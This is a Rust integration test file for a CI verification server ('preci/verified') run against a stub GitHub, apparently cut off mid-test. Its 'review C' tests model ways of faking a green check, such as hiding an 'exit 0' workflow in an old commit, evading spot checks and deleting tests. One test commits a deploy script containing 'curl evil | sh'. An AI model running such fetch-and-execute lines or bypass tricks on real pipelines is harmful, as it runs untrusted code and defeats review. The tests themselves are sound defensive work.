//! `preci/verified` end to end against the stub GitHub: facts in, check run out.

use std::collections::BTreeMap;
use std::path::{Path, PathBuf};
use std::process::Command;
use std::sync::OnceLock;

use preci_attest::bundle::{BUNDLE_SCHEMA, BundlePayload, sign_bundle};
use preci_attest::keys::{PublicKey, SecretKey};
use preci_attest::statement::{
    CONFIG_FORMAT, CheckOutcome, Outcome, Platform, RunPredicate, RunResult, sign_run,
};
use preci_core::config::{Os, parse_config};
use preci_core::policy::{PolicySet, effective};
use preci_core::repo_name::RepoName;
use preci_core::report::{Compliance, GuardFlag, GuardRule};
use preci_server::evaluate::{evaluate, sweep};
use preci_server::github::Credentials;
use preci_server::testutil::{START, advance, device_session, test_app};
use preci_server::{App, vals};
use preci_stubs::{StubCheckRun, StubGithub};

const SLUG: &str = "acme/app";
const REPO: &str = "github.com/acme/app";
const DAY: i64 = 24 * 3600;

const WORKFLOW: &str = "on:\n  workflow_dispatch:\n    inputs:\n      preci_legs: {type: string}\njobs:\n  test:\n    runs-on: ubuntu-latest\n    steps: [{run: npm test}]\n";

/// `test` covers a Linux and a Windows leg.
const CHECKS: &str = r#"
checks:
  test: { run: [npm, test], replaces: [ci.yml/test] }
hosted:
  - { id: ci.yml/test, leg: ubuntu-latest, name: test (ubuntu-latest), os: linux }
  - { id: ci.yml/test, leg: windows-latest, name: test (windows-latest), os: windows }
"#;
const UBUNTU: &str = "test (ubuntu-latest)";

// ---- the world --------------------------------------------------------------

fn git(dir: &Path, args: &[&str]) -> String {
    let out = Command::new("git")
        .current_dir(dir)
        .args(["-c", "user.name=dev", "-c", "user.email=dev@acme.test"])
        .args(["-c", "commit.gpgsign=false", "-c", "core.autocrlf=false"])
        .args(args)
        .output()
        .unwrap();
    assert!(
        out.status.success(),
        "git {args:?}: {}",
        String::from_utf8_lossy(&out.stderr)
    );
    String::from_utf8_lossy(&out.stdout).trim().to_string()
}

fn copy_dir(from: &Path, to: &Path) {
    std::fs::create_dir_all(to).unwrap();
    for entry in std::fs::read_dir(from).unwrap() {
        let entry = entry.unwrap();
        let to = to.join(entry.file_name());
        if entry.file_type().unwrap().is_dir() {
            copy_dir(&entry.path(), &to);
        } else {
            std::fs::copy(entry.path(), to).unwrap();
        }
    }
}

/// Made once per test process, because git is slow on Windows.
struct Template {
    dir: tempfile::TempDir,
    key: SecretKey,
    preci_yml: String,
    main: String,
    head: String,
}

fn template() -> &'static Template {
    static TEMPLATE: OnceLock<Template> = OnceLock::new();
    TEMPLATE.get_or_init(|| {
        let key = SecretKey::generate();
        let preci_yml = preci_yml(&[key.public()]);
        let dir = tempfile::tempdir().unwrap();
        let work = dir.path().join("work");
        std::fs::create_dir_all(work.join(".github/workflows")).unwrap();
        git(&work, &["init", "-q", "-b", "main"]);
        std::fs::write(work.join(".github/workflows/ci.yml"), WORKFLOW).unwrap();
        std::fs::write(work.join(".preci.yml"), &preci_yml).unwrap();
        git(&work, &["add", "."]);
        git(&work, &["commit", "-qm", "one"]);
        let main = git(&work, &["rev-parse", "HEAD"]);
        git(dir.path(), &["clone", "-q", "--bare", "work", "app.git"]);
        // Relative, so that a copy pushes to its own `app.git`.
        git(&work, &["remote", "add", "origin", "../app.git"]);
        git(&work, &["checkout", "-qb", "feat/x"]);
        let head = commit(&work, "a.txt", "two");
        Template {
            dir,
            key,
            preci_yml,
            main,
            head,
        }
    })
}

fn preci_yml(keys: &[PublicKey]) -> String {
    let keys: Vec<String> = keys.iter().map(|key| format!("\"{key}\"")).collect();
    format!(
        "version: 1\norg: {{ server: \"https://preci.acme.test\", bundle_keys: [{}] }}\n",
        keys.join(", ")
    )
}

/// Commits one file on the current branch and pushes it.
fn commit(work: &Path, file: &str, text: &str) -> String {
    std::fs::write(work.join(file), text).unwrap();
    git(work, &["add", "."]);
    git(work, &["commit", "-qm", "change"]);
    git(work, &["push", "-q", "-f", "origin", "HEAD"]);
    git(work, &["rev-parse", "HEAD"])
}

struct World {
    app: App,
    gh: StubGithub,
    work: PathBuf,
    /// The head of PR 1, `feat/x`.
    head: String,
    device: Device,
    _dir: tempfile::TempDir,
}

struct Device {
    key: SecretKey,
    id: String,
}

fn org_yml(stage: &str, spot: u8, rest: &str) -> String {
    format!("name: acme\nstage: {stage}\nspot_check_percent: {spot}\nallow: [[npm]]\n{rest}")
}

/// A server with the App on `acme/app`, policy version 7, one device, and PR 1 by `alice`.
fn world_with(org_yml: &str) -> World {
    let template = template();
    let dir = tempfile::tempdir().unwrap();
    copy_dir(template.dir.path(), dir.path());
    let gh = StubGithub::start();
    gh.set_time(START);
    gh.add_repo(SLUG, &dir.path().join("app.git"));
    let mut app = test_app();
    app.urls.github_api = gh.url();
    app.urls.github = gh.url();
    Credentials {
        app_id: gh.app_id(),
        client_id: gh.client_id().into(),
        slug: "preci-stub".into(),
        private_key: gh.private_key_pem().into(),
        webhook_secret: gh.webhook_secret().into(),
    }
    .save(app.store.as_ref())
    .unwrap();
    gh.open_pr(SLUG, "feat/x", "alice", false);
    let world = World {
        device: Device::new(&app),
        app,
        gh,
        work: dir.path().join("work"),
        head: template.head.clone(),
        _dir: dir,
    };
    world.publish(7, org_yml);
    world
}

impl Device {
    /// Another device of the same person.
    fn another(&self, app: &App) -> Self {
        let other = Self::new(app);
        let sql = "UPDATE devices SET user_id = (SELECT user_id FROM devices WHERE id = $1) WHERE id = $2";
        app.store.exec(sql, &vals![&self.id, &other.id]).unwrap();
        other
    }

    fn new(app: &App) -> Self {
        let (key, _) = device_session(app);
        let rows = app.store.query(
            "SELECT id FROM devices WHERE public_key = $1",
            &vals![key.public().to_string()],
        );
        let id = rows.unwrap()[0].text("id").unwrap().to_string();
        Self { key, id }
    }
}

fn files(org_yml: &str) -> BTreeMap<String, String> {
    BTreeMap::from([("org.yml".to_string(), org_yml.to_string())])
}

impl World {
    fn publish(&self, version: u64, org_yml: &str) {
        self.publish_signed(version, org_yml, &template().key);
    }

    /// Stores a bundle as the publish route does.
    fn publish_signed(&self, version: u64, org_yml: &str, key: &SecretKey) {
        let now = self.app.clock.now();
        let payload = BundlePayload {
            schema: BUNDLE_SCHEMA,
            org: "acme".into(),
            server: None,
            version,
            issued_at: now,
            expires_at: now + 30 * DAY,
            source_commit: "2".repeat(40),
            files: files(org_yml),
        };
        let public = key.public().to_string();
        let store = &self.app.store;
        store
            .exec(
                "INSERT INTO bundle_keys (public_key, created_at) VALUES ($1, $2) ON CONFLICT DO NOTHING",
                &vals![&public, now],
            )
            .unwrap();
        store
            .exec(
                "INSERT INTO bundles (version, envelope, public_key, source_commit, issued_at, \
                 expires_at, published_at) VALUES ($1, $2, $3, $4, $5, $6, $5)",
                &vals![
                    version as i64,
                    serde_json::to_string(&sign_bundle(&payload, key)).unwrap(),
                    &public,
                    "2".repeat(40),
                    now,
                    now + 30 * DAY
                ],
            )
            .unwrap();
    }

    /// A passing Linux run of `sha` under the policy `org_yml` and version `version`.
    fn run(&self, device: &Device, sha: &str, version: u64, org_yml: &str) -> RunPredicate {
        let set = PolicySet::from_files(&files(org_yml)).unwrap();
        let base = parse_config(&template().preci_yml).unwrap();
        let policy = effective(&set, &RepoName::parse(REPO).unwrap(), &base).unwrap();
        RunPredicate {
            nonce: String::new(),
            device_id: device.id.clone(),
            base_commit: git(&self.work, &["merge-base", "main", sha]),
            tree: git(&self.work, &["rev-parse", &format!("{sha}^{{tree}}")]),
            config_hash: policy.hash(),
            config_format: CONFIG_FORMAT,
            bundle_version: version,
            compliance: Compliance::Compliant,
            result: RunResult::Passed,
            checks: policy
                .config
                .checks
                .iter()
                .map(|(name, def)| CheckOutcome {
                    name: name.clone(),
                    status: Outcome::Passed,
                    required: def.required,
                    duration_ms: 5,
                    eval: None,
                    quarantined: vec![],
                    toolchain: None,
                })
                .collect(),
            guard: vec![],
            platform: Platform {
                os: Os::Linux,
                arch: "x86_64".into(),
                toolchain: BTreeMap::new(),
            },
            agent: None,
            preci_version: "0.2.0".into(),
            started_at: START,
            finished_at: START,
            host_runs: vec![],
        }
    }

    /// Stores a signed result as intake does.
    fn submit(&self, device: &Device, sha: &str, run: &RunPredicate) {
        let rows = self
            .app
            .store
            .query("SELECT COUNT(*) AS n FROM attestations", &[]);
        let run = RunPredicate {
            nonce: format!("{:064x}", rows.unwrap()[0].int("n").unwrap()),
            ..run.clone()
        };
        let envelope = sign_run(REPO, sha, &run, &device.key);
        self.app
            .store
            .exec(
                "INSERT INTO attestations (repo, sha, device_id, nonce, bundle_version, compliance, \
                 result, envelope, digest, received_at) VALUES ($1, $2, $3, $4, $5, 'x', 'x', $6, '', $7)",
                &vals![
                    REPO,
                    sha,
                    &device.id,
                    &run.nonce,
                    run.bundle_version as i64,
                    serde_json::to_string(&envelope).unwrap(),
                    self.app.clock.now()
                ],
            )
            .unwrap();
    }

    /// A good result for the head under the policy `org_yml`, version 7.
    fn submit_pass(&self, org_yml: &str) {
        let run = self.run(&self.device, &self.head, 7, org_yml);
        self.submit(&self.device, &self.head, &run);
    }

    /// A Linux run covers the only leg, so that no hosted job is needed.
    fn linux_only() -> String {
        org_yml("enforce", 0, &linux_checks())
    }

    fn evaluate(&self) {
        evaluate(&self.app, REPO, &self.head).unwrap();
    }

    fn pass_time(&self, seconds: i64) {
        advance(&self.app, seconds);
        self.gh.set_time(self.app.clock.now());
    }

    fn checks_at(&self, sha: &str) -> Vec<StubCheckRun> {
        self.gh.check_runs(SLUG, sha)
    }

    /// The one check run on the head: its conclusion, or its status while it has none.
    fn state(&self) -> String {
        let checks = self.checks_at(&self.head);
        assert_eq!(checks.len(), 1, "{checks:?}");
        assert_eq!(checks[0].name, "preci/verified");
        let check = checks[0].clone();
        check.conclusion.unwrap_or(check.status)
    }

    fn column(&self, table: &str, column: &str, sha: &str) -> Option<i64> {
        let rows = self.app.store.query(
            &format!("SELECT {column} AS v FROM {table} WHERE repo = $1 AND sha = $2"),
            &vals![REPO, sha],
        );
        rows.unwrap()
            .first()
            .and_then(|row| row.opt_int("v").unwrap())
    }

    fn suspended(&self, device: &Device) -> bool {
        let rows = self.app.store.query(
            "SELECT suspended_at, suspended_reason FROM devices WHERE id = $1",
            &vals![&device.id],
        );
        let row = &rows.unwrap()[0];
        let suspended = row.opt_int("suspended_at").unwrap().is_some();
        assert_eq!(
            suspended,
            row.opt_text("suspended_reason").unwrap().is_some()
        );
        suspended
    }

    fn run_jobs(&self) {
        self.app.jobs.run_due(&self.app).unwrap();
    }
}

fn linux_checks() -> String {
    CHECKS
        .lines()
        .filter(|line| !line.contains("windows"))
        .map(|line| format!("{line}\n"))
        .collect()
}

// ---- what is posted ---------------------------------------------------------

// ---- review C: every test states what should hold; a failing one is a finding ---------------

/// Merges a branch whose first commit weakens `file` and whose second one puts it back. Its pull
/// request changes `file` in no way. Returns the first commit.
fn hide_weak_version(w: &World, file: &str, weak: &str) -> String {
    git(&w.work, &["checkout", "-q", "main"]);
    let good = std::fs::read_to_string(w.work.join(file)).unwrap();
    git(&w.work, &["checkout", "-qb", "prep"]);
    let weakened = commit(&w.work, file, weak);
    commit(&w.work, file, &good);
    git(&w.work, &["checkout", "-q", "main"]);
    std::fs::write(w.work.join("other.txt"), "x").unwrap();
    git(&w.work, &["add", "."]);
    git(&w.work, &["commit", "-qm", "other"]);
    git(&w.work, &["merge", "-q", "--no-ff", "-m", "merge", "prep"]);
    git(&w.work, &["push", "-q", "origin", "main"]);
    assert_eq!(std::fs::read_to_string(w.work.join(file)).unwrap(), good);
    weakened
}

#[test]
fn c1a_weak_workflow_from_an_old_side_commit() {
    let mut w = world_with(&World::linux_only());
    let edited = WORKFLOW.replace("npm test", "exit 0");
    let weak = hide_weak_version(&w, ".github/workflows/ci.yml", &edited);
    git(&w.work, &["checkout", "-qb", "attack", &weak]);
    w.head = commit(&w.work, "a.txt", "broken code");
    w.gh.open_pr(SLUG, "attack", "mallory", false);
    w.evaluate();
    w.pass_time(900);
    w.evaluate();
    for run in w.gh.dispatched(SLUG) {
        w.gh.finish_run(run.id, &[(UBUNTU, "success", 1)]);
    }
    w.evaluate();
    let head_has = git(&w.work, &["show", "HEAD:.github/workflows/ci.yml"]);
    assert!(head_has.contains("exit 0"));
    assert_ne!(
        w.state(),
        "success",
        "green by a workflow that runs `exit 0`"
    );
}

#[test]
fn c1b_weak_config_from_an_old_side_commit() {
    let policy = World::linux_only();
    let mut w = world_with(&policy);
    // main requires `lint` as well.
    git(&w.work, &["checkout", "-q", "main"]);
    let with_lint = format!(
        "{}checks:\n  lint: {{ run: [npm, run, lint] }}\n",
        template().preci_yml
    );
    commit(&w.work, ".preci.yml", &with_lint);
    let weak = hide_weak_version(&w, ".preci.yml", &template().preci_yml);
    git(&w.work, &["checkout", "-qb", "attack", &weak]);
    w.head = commit(&w.work, "a.txt", "does not lint");
    w.gh.open_pr(SLUG, "attack", "mallory", false);
    w.submit_pass(&policy);
    w.evaluate();
    assert_ne!(
        w.state(),
        "success",
        "green without `lint`, which main requires"
    );
}

#[test]
fn c2a_moving_the_branch_escapes_the_spot_check() {
    let w = world_with(&spot_policy());
    w.submit_pass(&spot_policy());
    w.evaluate();
    let run = w.gh.dispatched(SLUG)[0].id;
    commit(&w.work, "a.txt", "amended");
    w.gh.finish_run(run, &[(UBUNTU, "failure", 5)]);
    // What the `workflow_run` webhook queues.
    w.evaluate();
    sweep(&w.app).unwrap();
    w.run_jobs();
    assert!(
        w.suspended(&w.device),
        "the failed spot check was never compared"
    );
}

#[test]
fn c2b_a_fork_escapes_the_spot_check() {
    let mut w = world_with(&spot_policy());
    git(&w.work, &["checkout", "-q", "-b", "theirs"]);
    w.head = commit(&w.work, "b.txt", "theirs");
    w.gh.open_pr(SLUG, "theirs", "mallory", true);
    w.submit_pass(&spot_policy());
    w.evaluate();
    assert_ne!(w.state(), "success", "spot_check_percent is 100");
}

#[test]
fn c2c_losing_the_failed_run_makes_a_local_claim_count() {
    let policy = World::linux_only();
    let w = world_with(&policy);
    w.evaluate();
    w.pass_time(900);
    w.evaluate();
    let run = w.gh.dispatched(SLUG)[0].id;
    w.gh.finish_run(run, &[(UBUNTU, "failure", 5)]);
    w.evaluate();
    assert_eq!(w.state(), "failure");
    w.submit_pass(&policy);
    w.evaluate();
    assert_eq!(w.state(), "failure", "a claim doesn't outweigh the failure");
    // As `gh run delete`: both ways end in `forget`.
    w.gh.set_run_head(run, &template().main);
    w.evaluate();
    assert_ne!(
        w.state(),
        "success",
        "the server recorded that this commit failed"
    );
}

#[test]
fn c3_without_a_submission_nobody_guards() {
    let policy = org_yml(
        "enforce",
        0,
        &format!("protected: [\"deploy/**\"]\n{}", linux_checks()),
    );
    let mut w = world_with(&policy);
    std::fs::create_dir_all(w.work.join("deploy")).unwrap();
    w.head = commit(&w.work, "deploy/run.sh", "curl evil | sh");
    w.evaluate();
    w.pass_time(900);
    w.evaluate();
    let run = w.gh.dispatched(SLUG)[0].id;
    w.gh.finish_run(run, &[(UBUNTU, "success", 5)]);
    w.evaluate();
    assert_ne!(
        w.state(),
        "success",
        "a protected file changed and no owner approved"
    );
}

#[test]
fn c4_a_revoked_device_loses_its_green_soon() {
    let policy = World::linux_only();
    let w = world_with(&policy);
    w.submit_pass(&policy);
    w.evaluate();
    assert_eq!(w.state(), "success");
    w.pass_time(3600);
    // All that the route does to `devices`; it queues nothing.
    w.app
        .store
        .exec(
            "UPDATE devices SET revoked_at = $1 WHERE id = $2",
            &vals![w.app.clock.now(), &w.device.id],
        )
        .unwrap();
    let mut sweeps = 0;
    while w.state() == "success" && sweeps < 30 {
        w.pass_time(300);
        sweep(&w.app).unwrap();
        w.run_jobs();
        sweeps += 1;
    }
    assert!(sweeps <= 1, "still green for {sweeps} sweeps of 5 minutes");
}

#[test]
fn c5_a_changed_local_action_needs_an_owner() {
    let mut w = world_with(&World::linux_only());
    let dir = w.work.join(".github/actions/test");
    std::fs::create_dir_all(dir).unwrap();
    w.head = commit(
        &w.work,
        ".github/actions/test/action.yml",
        "runs: {using: composite, steps: [{run: exit 0, shell: bash}]}\n",
    );
    w.evaluate();
    w.pass_time(900);
    w.evaluate();
    assert!(w.gh.dispatched(SLUG).is_empty());
}

#[test]
fn c6_requests_per_sweep_for_a_pr_that_waits_for_a_person() {
    let policy = World::linux_only();
    let w = world_with(&policy);
    git(&w.work, &["checkout", "-q", "main"]);
    commit(&w.work, "CODEOWNERS", "* @carol\n");
    let mut run = w.run(&w.device, &w.head, 7, &policy);
    run.guard = vec![GuardFlag {
        rule: GuardRule::SkipMarkerAdded,
        file: Some("a.test.ts".into()),
        line: Some(1),
        message: String::new(),
    }];
    w.submit(&w.device, &w.head, &run);
    w.evaluate();
    assert_eq!(w.state(), "action_required");
    // The policy is new for the first sweeps.
    w.pass_time(3600);
    sweep(&w.app).unwrap();
    w.run_jobs();
    let before = w.gh.requests().len();
    for _ in 0..12 {
        w.pass_time(300);
        sweep(&w.app).unwrap();
        w.run_jobs();
    }
    let hour = w.gh.requests().len() - before;
    println!("{hour} requests an hour");
    assert!(hour <= 60, "{hour} requests an hour");
    // A review whose webhook got lost counts within the hour, also when sweeps were late.
    w.gh.set_permission(SLUG, "carol", "write");
    w.gh.review(SLUG, 1, "carol", "APPROVED");
    for minutes in [25, 5, 25] {
        w.pass_time(minutes * 60);
        sweep(&w.app).unwrap();
        w.run_jobs();
    }
    assert_eq!(w.state(), "success");
}

#[test]
fn c7_an_unreadable_config_is_explained() {
    let mut w = world_with(&World::linux_only());
    std::fs::write(w.work.join(".preci.yml"), [0xff, 0xfe, 0x00]).unwrap();
    git(&w.work, &["commit", "-qam", "binary"]);
    git(&w.work, &["push", "-q", "origin", "HEAD"]);
    w.head = git(&w.work, &["rev-parse", "HEAD"]);
    let result = evaluate(&w.app, REPO, &w.head);
    println!("{result:?}");
    assert!(!w.checks_at(&w.head).is_empty(), "no check says why");
}

fn spot_policy() -> String {
    org_yml("enforce", 100, &linux_checks())
}

#[test]
fn c11_an_old_result_does_not_beat_a_newer_policy_in_a_new_pr() {
    let old = World::linux_only();
    let mut w = world_with(&old);
    git(&w.work, &["checkout", "-qb", "later"]);
    w.head = commit(&w.work, "a.txt", "kept for later");
    w.submit_pass(&old);
    // Two months on, the policy asks for `lint` too, and version 7 has long expired.
    w.pass_time(60 * DAY);
    let lint = "  lint: { run: [npm, run, lint] }\nhosted:";
    w.publish(
        8,
        &org_yml("enforce", 0, &linux_checks().replace("hosted:", lint)),
    );
    w.gh.open_pr(SLUG, "later", "mallory", false);
    w.evaluate();
    assert_ne!(
        w.state(),
        "success",
        "green without `lint`, under an expired policy"
    );
}

// ---- C1: the default branch as it is now decides --------------------------------------------

/// Commits `file` on main and pushes it. The work folder is on `feat/x` afterwards.
fn on_main(w: &World, file: &str, text: &str) -> String {
    git(&w.work, &["checkout", "-q", "main"]);
    if let Some(folder) = w.work.join(file).parent() {
        std::fs::create_dir_all(folder).unwrap();
    }
    let sha = commit(&w.work, file, text);
    git(&w.work, &["checkout", "-q", "feat/x"]);
    sha
}

fn summary(w: &World) -> String {
    w.checks_at(&w.head)[0].summary.clone()
}

fn with_lint() -> String {
    format!(
        "{}checks:\n  lint: {{ run: [npm, run, lint] }}\n",
        template().preci_yml
    )
}

const UPDATE: &str = "`git fetch origin && git merge origin/main`";

#[test]
fn a_config_changed_on_main_asks_to_update_the_branch() {
    let policy = World::linux_only();
    let mut w = world_with(&policy);
    on_main(&w, ".preci.yml", &with_lint());
    w.submit_pass(&policy);
    w.evaluate();
    assert_eq!(w.state(), "action_required");
    assert!(
        summary(&w).contains("Update this branch"),
        "{}",
        summary(&w)
    );
    assert!(summary(&w).ends_with(UPDATE), "{}", summary(&w));
    // What the message says helps.
    git(&w.work, &["fetch", "-q", "origin"]);
    git(&w.work, &["merge", "-q", "origin/main", "-m", "update"]);
    git(&w.work, &["push", "-q", "origin", "HEAD"]);
    w.head = git(&w.work, &["rev-parse", "HEAD"]);
    w.evaluate();
    assert_eq!(w.state(), "in_progress");
}

#[test]
fn a_config_first_added_after_the_branch_asks_too() {
    let policy = World::linux_only();
    let mut w = world_with(&policy);
    git(&w.work, &["checkout", "-q", "main"]);
    git(&w.work, &["rm", "-q", ".preci.yml"]);
    git(&w.work, &["commit", "-qm", "no config"]);
    git(&w.work, &["checkout", "-qb", "early"]);
    w.head = commit(&w.work, "a.txt", "early");
    git(&w.work, &["checkout", "-q", "main"]);
    commit(&w.work, ".preci.yml", &with_lint());
    w.gh.open_pr(SLUG, "early", "bob", false);
    w.submit_pass(&policy);
    w.evaluate();
    assert_eq!(w.state(), "action_required");
    assert!(summary(&w).ends_with(UPDATE), "{}", summary(&w));
}

#[test]
fn a_new_key_or_comment_on_main_forces_no_update() {
    let policy = World::linux_only();
    let w = world_with(&policy);
    let more = preci_yml(&[template().key.public(), SecretKey::generate().public()]);
    on_main(&w, ".preci.yml", &format!("# keys\n{more}"));
    w.submit_pass(&policy);
    w.evaluate();
    assert_eq!(w.state(), "success", "{}", summary(&w));
}

#[test]
fn a_long_lived_branch_can_take_over_only_the_config() {
    let policy = World::linux_only();
    let mut w = world_with(&policy);
    on_main(&w, ".preci.yml", &with_lint());
    w.head = commit(&w.work, ".preci.yml", &with_lint());
    w.gh.review(SLUG, 1, "nobody", "COMMENTED");
    w.evaluate();
    let said = summary(&w);
    assert!(!said.contains("Update this branch"), "{said}");
}

#[test]
fn a_change_on_main_does_not_take_a_green_back() {
    let policy = World::linux_only();
    let w = world_with(&policy);
    w.submit_pass(&policy);
    w.evaluate();
    assert_eq!(w.state(), "success");
    on_main(&w, ".preci.yml", &with_lint());
    on_main(
        &w,
        ".github/workflows/ci.yml",
        &format!("# new\n{WORKFLOW}"),
    );
    w.evaluate();
    assert_eq!(w.state(), "success", "{}", summary(&w));
}

/// Merging a part of the branch moves the commit where it left main.
#[test]
fn merging_a_part_of_the_branch_does_not_take_a_green_back() {
    let policy = World::linux_only();
    let mut w = world_with(&policy);
    let part = w.head.clone();
    w.head = commit(&w.work, "b.txt", "three");
    let early = w.run(&w.device, &w.head, 7, &policy);
    w.submit(&w.device, &w.head, &early);
    w.evaluate();
    assert_eq!(w.state(), "success");
    git(&w.work, &["checkout", "-q", "main"]);
    git(&w.work, &["merge", "-q", "--no-ff", "-m", "part", &part]);
    git(&w.work, &["push", "-q", "origin", "main"]);
    git(&w.work, &["checkout", "-q", "feat/x"]);
    w.evaluate();
    assert_eq!(w.state(), "success", "{}", summary(&w));
    // A result from the new start counts as well.
    w.submit_pass(&policy);
    w.evaluate();
    assert_eq!(w.state(), "success", "{}", summary(&w));

    // Another commit has no green to keep.
    w.head = commit(&w.work, "c.txt", "four");
    let old_start = RunPredicate {
        base_commit: early.base_commit,
        ..w.run(&w.device, &w.head, 7, &policy)
    };
    w.submit(&w.device, &w.head, &old_start);
    w.evaluate();
    assert_eq!(w.state(), "action_required");
    assert!(summary(&w).ends_with("`preci verify`"), "{}", summary(&w));
}

/// One rule refuses it, so no other rule may count it.
#[test]
fn a_result_measured_from_another_commit_counts_nowhere() {
    let w = world_with(&spot_policy());
    let run = RunPredicate {
        base_commit: w.head.clone(),
        ..w.run(&w.device, &w.head, 7, &spot_policy())
    };
    w.submit(&w.device, &w.head, &run);
    w.evaluate();
    assert_eq!(w.state(), "action_required");
    for table in ["trusted_results", "spot_picks", "spot_claims", "passes"] {
        let rows = w.app.store.query(&format!("SELECT sha FROM {table}"), &[]);
        assert!(rows.unwrap().is_empty(), "{table}");
    }
    assert!(w.gh.dispatched(SLUG).is_empty());
}

/// An update is all that helps, so that is all it says.
#[test]
fn an_outdated_branch_with_a_wrong_base_gets_one_message() {
    let policy = World::linux_only();
    let w = world_with(&policy);
    on_main(&w, ".preci.yml", &with_lint());
    let run = RunPredicate {
        base_commit: w.head.clone(),
        ..w.run(&w.device, &w.head, 7, &policy)
    };
    w.submit(&w.device, &w.head, &run);
    w.evaluate();
    let said = summary(&w);
    assert!(said.ends_with(UPDATE), "{said}");
    assert!(!said.contains("preci verify"), "{said}");
}

#[test]
fn the_default_branch_may_have_another_name() {
    let policy = World::linux_only();
    let w = world_with(&policy);
    on_main(&w, ".preci.yml", &with_lint());
    let bare = w.work.join("../app.git");
    git(&bare, &["branch", "-m", "main", "trunk"]);
    w.evaluate();
    assert_eq!(w.state(), "action_required");
    let said = summary(&w);
    assert!(said.ends_with("git merge origin/trunk`"), "{said}");
}

#[test]
fn an_older_workflow_asks_to_update_the_branch() {
    let w = world_with(&World::linux_only());
    on_main(
        &w,
        ".github/workflows/ci.yml",
        &format!("# new\n{WORKFLOW}"),
    );
    w.evaluate();
    w.pass_time(900);
    w.evaluate();
    assert_eq!(w.state(), "action_required");
    assert!(w.gh.dispatched(SLUG).is_empty());
    assert!(summary(&w).ends_with(UPDATE), "{}", summary(&w));
}

#[test]
fn a_changed_reusable_workflow_needs_an_owner() {
    let mut w = world_with(&World::linux_only());
    let calls = WORKFLOW.replace(
        "    runs-on: ubuntu-latest\n    steps: [{run: npm test}]\n",
        "    uses: ./.github/workflows/shared.yml\n",
    );
    on_main(&w, ".github/workflows/shared.yml", "on: workflow_call\n");
    on_main(&w, ".github/workflows/unused.yml", "on: push\n");
    on_main(&w, ".github/workflows/ci.yml", &calls);
    git(&w.work, &["merge", "-q", "main", "-m", "update"]);
    // Nothing calls this one.
    w.head = commit(
        &w.work,
        ".github/workflows/unused.yml",
        "on: pull_request\n",
    );
    let first = w.head.clone();
    evaluate(&w.app, REPO, &first).unwrap();
    w.pass_time(900);
    evaluate(&w.app, REPO, &first).unwrap();
    assert_eq!(w.gh.dispatched(SLUG).len(), 1);
    w.head = commit(
        &w.work,
        ".github/workflows/shared.yml",
        "on: [workflow_call]\n",
    );
    w.evaluate();
    w.pass_time(900);
    w.evaluate();
    assert_eq!(w.state(), "action_required");
    assert_eq!(w.gh.dispatched(SLUG).len(), 1);
    let said = summary(&w);
    // The other one is a protected file, which hosted CI doesn't wait for.
    let judged = "a workflow that has to check it: .github/workflows/shared.yml.";
    assert!(said.contains(judged), "{said}");
}

#[test]
fn a_branch_without_a_common_commit_is_explained() {
    let mut w = world_with(&World::linux_only());
    git(&w.work, &["checkout", "-q", "--orphan", "alone"]);
    w.head = commit(&w.work, "a.txt", "alone");
    w.gh.open_pr(SLUG, "alone", "bob", false);
    w.evaluate();
    assert_eq!(w.state(), "action_required");
    assert!(
        summary(&w).contains("no commit in common"),
        "{}",
        summary(&w)
    );
}

#[test]
fn an_unreadable_config_on_main_is_explained() {
    let w = world_with(&World::linux_only());
    w.evaluate();
    git(&w.work, &["checkout", "-q", "main"]);
    std::fs::write(w.work.join(".preci.yml"), [0xff, 0xfe, 0x00]).unwrap();
    git(&w.work, &["commit", "-qam", "binary"]);
    git(&w.work, &["push", "-q", "origin", "main"]);
    w.evaluate();
    assert_eq!(w.state(), "action_required");
    assert!(summary(&w).contains("UTF-8"), "{}", summary(&w));
}

// ---- I3: what the server guards itself ------------------------------------------------------

/// The hosted run of the head passes.
fn hosted_passes(w: &World) {
    w.evaluate();
    w.pass_time(900);
    w.evaluate();
    let run = w.gh.dispatched(SLUG).last().unwrap().id;
    w.gh.finish_run(run, &[(UBUNTU, "success", 5)]);
    w.evaluate();
}

/// `file` on main, and a new branch from there with PR 2.
fn branch_with(w: &mut World, file: &str, text: &str) {
    git(&w.work, &["checkout", "-q", "main"]);
    if let Some(folder) = w.work.join(file).parent() {
        std::fs::create_dir_all(folder).unwrap();
    }
    commit(&w.work, file, text);
    git(&w.work, &["checkout", "-qb", "next"]);
    w.head = commit(&w.work, "a.txt", "next");
    w.gh.open_pr(SLUG, "next", "bob", false);
}

fn change(w: &mut World, args: &[&str]) {
    git(&w.work, args);
    git(&w.work, &["commit", "-qam", "change"]);
    git(&w.work, &["push", "-q", "origin", "HEAD"]);
    w.head = git(&w.work, &["rev-parse", "HEAD"]);
}

#[test]
fn a_deleted_test_needs_an_owner_whatever_the_submission_says() {
    let policy = World::linux_only();
    let mut w = world_with(&policy);
    branch_with(&mut w, "src/a.test.ts", "test('a', () => {})\n");
    change(&mut w, &["rm", "-q", "src/a.test.ts"]);
    w.submit_pass(&policy);
    w.evaluate();
    assert_eq!(w.state(), "action_required");
    assert!(summary(&w).contains("src/a.test.ts"), "{}", summary(&w));
}

#[test]
fn a_test_renamed_away_needs_an_owner() {
    let mut w = world_with(&World::linux_only());
    let text = "one\ntwo\nthree\nfour\n";
    branch_with(&mut w, "src/a.test.ts", text);
    change(&mut w, &["mv", "src/a.test.ts", "src/a.old"]);
    hosted_passes(&w);
    assert_eq!(w.state(), "action_required");
    // A test that stays a test is fine.
    change(&mut w, &["mv", "src/a.old", "src/b.test.ts"]);
    hosted_passes(&w);
    assert_eq!(w.state(), "success", "{}", summary(&w));
    let said = summary(&w);
    assert!(said.contains("fewer assertions"), "{said}");
}

#[test]
fn only_the_protected_section_of_a_file_counts() {
    let mut w = world_with(&World::linux_only());
    let text = |name: &str, args: &str| {
        format!("[project]\nname = \"{name}\"\n[tool.pytest.ini_options]\naddopts = \"{args}\"\n")
    };
    branch_with(&mut w, "pyproject.toml", &text("a", "-q"));
    w.head = commit(&w.work, "pyproject.toml", &text("b", "-q"));
    hosted_passes(&w);
    assert_eq!(w.state(), "success", "{}", summary(&w));
    w.head = commit(&w.work, "pyproject.toml", &text("b", "-k nothing"));
    hosted_passes(&w);
    assert_eq!(w.state(), "action_required");
}

#[test]
fn a_list_that_github_cuts_off_needs_an_owner() {
    let mut w = world_with(&World::linux_only());
    for i in 0..300 {
        std::fs::write(w.work.join(format!("f{i}.txt")), "x").unwrap();
    }
    w.head = commit(&w.work, "f.txt", "x");
    hosted_passes(&w);
    assert_eq!(w.state(), "action_required");
    let said = summary(&w);
    assert!(
        said.contains("more files changed than GitHub lists"),
        "{said}"
    );
